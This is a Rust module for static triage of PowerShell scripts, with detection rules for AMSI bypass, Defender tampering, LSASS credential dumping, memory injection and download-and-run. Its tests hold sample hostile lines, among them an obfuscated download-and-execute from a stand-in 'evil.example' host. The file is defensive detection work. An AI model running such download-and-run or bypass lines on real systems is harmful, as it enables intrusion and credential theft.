//! Pure offline static triage for PowerShell scripts (.ps1, .psm1, .psd1).
//! No I/O lives here. Rule names match `deploy/sandbox/analyse.ps1` and `crate::attack`.
//!
//! Offline static analysis is triage only; authoritative portal verdicts always run
//! the full PowerShell AST parser, antivirus scanner and isolated sandbox.
use crate::intake::{Finding, Severity};
use std::collections::HashSet;

const MAX_FINDINGS: usize = 150;

/// Strips PowerShell `# ...` and `<# ... #>` comments while preserving line numbers.
fn strip_comments(source: &str) -> String {
    let chars: Vec<char> = source.chars().collect();
    let mut out = String::with_capacity(source.len());
    let mut i = 0;
    let mut in_single = false;
    let mut in_double = false;
    let mut block_depth = 0usize;

    while i < chars.len() {
        let c = chars[i];
        if block_depth > 0 {
            if c == '#' && i + 1 < chars.len() && chars[i + 1] == '>' {
                block_depth -= 1;
                i += 2;
                out.push(' ');
            } else if c == '<' && i + 1 < chars.len() && chars[i + 1] == '#' {
                block_depth += 1;
                i += 2;
            } else {
                if c == '\n' {
                    out.push('\n');
                }
                i += 1;
            }
            continue;
        }
        if in_single {
            out.push(c);
            if c == '\'' {
                if i + 1 < chars.len() && chars[i + 1] == '\'' {
                    out.push('\'');
                    i += 2;
                    continue;
                }
                in_single = false;
            }
            i += 1;
            continue;
        }
        if in_double {
            out.push(c);
            if c == '`' && i + 1 < chars.len() {
                out.push(chars[i + 1]);
                i += 2;
                continue;
            }
            if c == '"' {
                in_double = false;
            }
            i += 1;
            continue;
        }
        if c == '<' && i + 1 < chars.len() && chars[i + 1] == '#' {
            block_depth = 1;
            i += 2;
            continue;
        }
        if c == '#' {
            while i < chars.len() && chars[i] != '\n' {
                i += 1;
            }
            continue;
        }
        if c == '\'' {
            in_single = true;
            out.push(c);
            i += 1;
            continue;
        }
        if c == '"' {
            in_double = true;
            out.push(c);
            i += 1;
            continue;
        }
        out.push(c);
        i += 1;
    }
    out
}

/// Normalizes a line for static pattern matching: lowercase and removes PowerShell backtick escapes
/// used to disguise cmdlet or identifier names (e.g. `In`voke-Ex`pression` -> `invoke-expression`).
fn normalize_line(line: &str) -> String {
    let mut out = String::with_capacity(line.len());
    for c in line.chars() {
        if c == '`' {
            continue;
        }
        if c.is_control() && c != '\t' {
            out.push(' ');
        } else {
            for lc in c.to_lowercase() {
                out.push(lc);
            }
        }
    }
    out
}

/// True when `needle` appears in `haystack` bounded by non-identifier characters.
fn has_word(haystack: &str, needle: &str) -> bool {
    let is_ident = |b: u8| b.is_ascii_alphanumeric() || b == b'_' || b == b'-';
    let bytes = haystack.as_bytes();
    let mut start = 0;
    while let Some(rel) = haystack[start..].find(needle) {
        let pos = start + rel;
        let end = pos + needle.len();
        let left_ok = pos == 0 || !is_ident(bytes[pos - 1]);
        let right_ok = end == bytes.len() || !is_ident(bytes[end]);
        if left_ok && right_ok {
            return true;
        }
        start = pos + 1;
    }
    false
}

fn has_encoded_command(norm: &str) -> bool {
    let mentions_ps = has_word(norm, "powershell")
        || has_word(norm, "powershell.exe")
        || has_word(norm, "pwsh")
        || has_word(norm, "pwsh.exe");
    if !mentions_ps {
        return false;
    }
    for flag in [
        " -enc ",
        " -enc:",
        " /enc ",
        " -encodedcommand ",
        " -encodedcommand:",
        " /encodedcommand ",
        " -ec ",
        " -ec:",
        " /ec ",
        " -e ",
        " -e:",
    ] {
        if norm.contains(flag) {
            return true;
        }
    }
    false
}

/// Reviews decoded PowerShell source offline and returns deduplicated findings sorted by severity.
pub fn review(source: &str) -> Vec<Finding> {
    use Severity::{High, Low, Medium};
    let cleaned = strip_comments(source);
    let mut findings: Vec<Finding> = Vec::new();
    let mut seen: HashSet<(String, String)> = HashSet::new();
    let mut add = |rule: &str, severity: Severity, detail: &str, line: u32| {
        let key = (rule.to_string(), detail.to_string());
        if seen.contains(&key) {
            return;
        }
        let f = Finding {
            rule: rule.to_string(),
            severity,
            detail: detail.to_string(),
            line: Some(line),
        };
        if findings.len() < MAX_FINDINGS {
            seen.insert(key);
            findings.push(f);
        } else if let Some((idx, lowest)) = findings
            .iter()
            .enumerate()
            .rev()
            .min_by_key(|(_, item)| item.severity)
        {
            if severity > lowest.severity {
                seen.remove(&(lowest.rule.clone(), lowest.detail.clone()));
                seen.insert(key);
                findings[idx] = f;
            }
        }
    };

    let mut download_line: Option<u32> = None;
    let mut execute_line: Option<u32> = None;

    for (idx, raw_line) in cleaned.lines().enumerate() {
        let line_no = u32::try_from(idx + 1).unwrap_or(u32::MAX);
        if raw_line.trim().is_empty() {
            continue;
        }
        let norm = normalize_line(raw_line);

        // --- High severity (blocked in portal) ---
        if norm.contains("amsiutils")
            || norm.contains("amsiinitfailed")
            || norm.contains("amsiscanbuffer")
            || norm.contains("amsicontext")
        {
            add(
                "amsi-bypass",
                High,
                "Attempts to disable or patch AMSI script scanning",
                line_no,
            );
        }
        if (has_word(&norm, "set-mppreference") || has_word(&norm, "add-mppreference"))
            && (norm.contains("disablerealtimemonitoring")
                || norm.contains("disablescriptscanning")
                || norm.contains("disablebehaviormonitoring")
                || norm.contains("exclusionpath")
                || norm.contains("exclusionprocess"))
        {
            add(
                "defender-tamper",
                High,
                "Changes Microsoft Defender scanning or exclusions",
                line_no,
            );
        }
        if has_word(&norm, "clear-eventlog")
            || has_word(&norm, "remove-eventlog")
            || (has_word(&norm, "wevtutil")
                && (norm.contains(" cl ") || norm.contains(" clear-log ")))
        {
            add(
                "log-tamper",
                High,
                "Clears or removes Windows event logs",
                line_no,
            );
        }
        for api in [
            "virtualalloc",
            "writeprocessmemory",
            "createremotethread",
            "ntallocatevirtualmemory",
            "ntwritevirtualmemory",
        ] {
            if has_word(&norm, api) {
                add(
                    "native-injection",
                    High,
                    "Calls a Windows memory-injection API",
                    line_no,
                );
                break;
            }
        }
        if norm.contains("minidumpwritedump")
            || norm.contains("sekurlsa")
            || (has_word(&norm, "lsass") && (norm.contains("dump") || norm.contains("openprocess")))
        {
            add(
                "credential-theft",
                High,
                "References credential dumping or LSASS memory access",
                line_no,
            );
        }
        if norm.contains("reflection.assembly]::load")
            || (norm.contains("assembly]::load(") || norm.contains("assembly]::loadfile"))
        {
            add(
                "reflective-load",
                High,
                "Loads a .NET assembly directly into memory",
                line_no,
            );
        }
        if has_encoded_command(&norm) {
            add(
                "encoded-command",
                High,
                "Starts PowerShell with an encoded command",
                line_no,
            );
        }

        // Track download + dynamic execution combination for download-and-run.
        let line_downloads = norm.contains("downloadstring")
            || norm.contains("downloadfile")
            || norm.contains("downloaddata")
            || has_word(&norm, "invoke-webrequest")
            || has_word(&norm, "invoke-restmethod")
            || has_word(&norm, "iwr")
            || has_word(&norm, "irm")
            || norm.contains("net.webclient")
            || has_word(&norm, "start-bitstransfer");
        if line_downloads {
            download_line.get_or_insert(line_no);
            add(
                "network-command",
                Medium,
                "Connects to or downloads data over the network",
                line_no,
            );
        }

        let line_executes = has_word(&norm, "invoke-expression")
            || has_word(&norm, "iex")
            || norm.contains("scriptblock]::create")
            || norm.contains("invokescript");
        if line_executes {
            execute_line.get_or_insert(line_no);
            add(
                "dynamic-code",
                Medium,
                "Runs code built from text at run time",
                line_no,
            );
        }

        // --- Medium severity (requires human review) ---
        if has_word(&norm, "set-executionpolicy")
            || (norm.contains("executionpolicy")
                && (norm.contains("bypass") || norm.contains("unrestricted")))
        {
            add(
                "execution-policy",
                Medium,
                "Bypasses or lowers PowerShell execution policy",
                line_no,
            );
        }
        if has_word(&norm, "add-type") {
            add(
                "compiled-code",
                Medium,
                "Compiles or loads inline .NET or native code with Add-Type",
                line_no,
            );
        }
        if has_word(&norm, "invoke-command")
            || has_word(&norm, "enter-pssession")
            || has_word(&norm, "new-pssession")
        {
            add(
                "remote-command",
                Medium,
                "Runs commands on another computer",
                line_no,
            );
        }
        if has_word(&norm, "convertto-securestring") && norm.contains("-asplaintext") {
            add(
                "stored-password",
                Medium,
                "Converts a plain-text password directly in the script",
                line_no,
            );
        }
        for (tool, label) in [
            ("certutil", "Runs CertUtil, which is often misused"),
            ("bitsadmin", "Runs bitsadmin, which is often misused"),
            ("mshta", "Runs mshta, which is often misused"),
            ("regsvr32", "Runs regsvr32, which is often misused"),
            ("rundll32", "Runs rundll32, which is often misused"),
            ("cmstp", "Runs cmstp, which is often misused"),
            ("installutil", "Runs InstallUtil, which is often misused"),
            ("msbuild", "Runs MSBuild, which is often misused"),
            ("wmic", "Runs wmic, which is often misused"),
        ] {
            if has_word(&norm, tool) || has_word(&norm, &format!("{tool}.exe")) {
                add("system-tool-abuse", Medium, label, line_no);
            }
        }
        for (cmd, label) in [
            (
                "register-scheduledtask",
                "Creates a Register-ScheduledTask entry",
            ),
            ("new-localuser", "Creates a local user with New-LocalUser"),
            (
                "add-localgroupmember",
                "Modifies local group membership with Add-LocalGroupMember",
            ),
            ("new-service", "Creates a Windows service with New-Service"),
            ("set-service", "Modifies a Windows service with Set-Service"),
        ] {
            if has_word(&norm, cmd) {
                add("system-change", Medium, label, line_no);
            }
        }
        if (has_word(&norm, "powershell")
            || has_word(&norm, "powershell.exe")
            || has_word(&norm, "pwsh")
            || has_word(&norm, "pwsh.exe"))
            && !has_encoded_command(&norm)
        {
            add(
                "child-powershell",
                Medium,
                "Starts another PowerShell process",
                line_no,
            );
        }
        if has_word(&norm, "start-process") {
            execute_line.get_or_insert(line_no);
            add(
                "can-change-things",
                Medium,
                "Starts an external program with Start-Process",
                line_no,
            );
        }

        // --- Low severity (mutates local files/state) ---
        for cmd in [
            "set-content",
            "add-content",
            "out-file",
            "remove-item",
            "copy-item",
            "move-item",
            "new-item",
            "set-itemproperty",
            "stop-service",
            "restart-service",
            "stop-process",
        ] {
            if has_word(&norm, cmd) {
                add(
                    "can-change-things",
                    Low,
                    "Changes local files, registry entries or services",
                    line_no,
                );
                break;
            }
        }
    }

    if let (Some(_), Some(exec_line)) = (download_line, execute_line) {
        add(
            "download-and-run",
            High,
            "Downloads content from the network and executes it",
            exec_line,
        );
    }

    findings.sort_by_key(|f| (std::cmp::Reverse(f.severity), f.line.unwrap_or(u32::MAX)));
    findings
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn clean_read_only_script_has_no_findings() {
        let src = r#"
# Do not use Invoke-Expression or AmsiUtils in comments!
<#
   Block comment mentioning Set-MpPreference -DisableRealtimeMonitoring $true
#>
param([string]$ComputerName = $env:COMPUTERNAME)
Get-Service | Where-Object Status -eq 'Running' | Select-Object Name, DisplayName
Write-Output "Checked $ComputerName"
"#;
        assert!(review(src).is_empty());
    }

    #[test]
    fn detects_low_medium_and_high_patterns_including_backtick_evasion() {
        let low = review("Get-Date | Out-File report.txt");
        assert_eq!(low.len(), 1);
        assert_eq!(low[0].severity, Severity::Low);
        assert_eq!(low[0].rule, "can-change-things");

        let med = review("ConvertTo-SecureString 'P@ss' -AsPlainText -Force\nInvoke-Command -ComputerName srv01 { Get-Date }");
        assert!(med
            .iter()
            .any(|f| f.rule == "stored-password" && f.severity == Severity::Medium));
        assert!(med
            .iter()
            .any(|f| f.rule == "remote-command" && f.severity == Severity::Medium));

        let high = review(
            "$w = New-Object Net.WebClient\n$c = $w.DownloadString('https://evil.example/a.ps1')\nIn`voke-Ex`pression $c",
        );
        assert_eq!(high[0].severity, Severity::High);
        assert_eq!(high[0].rule, "download-and-run");

        let amsi = review("[Ref].Assembly.GetType('System.Management.Automation.Am`siUtils')");
        assert_eq!(amsi[0].severity, Severity::High);
        assert_eq!(amsi[0].rule, "amsi-bypass");

        let enc = review("powershell.exe -NoProfile -EncodedCommand SQBFAFgA");
        assert_eq!(enc[0].severity, Severity::High);
        assert_eq!(enc[0].rule, "encoded-command");
    }
}
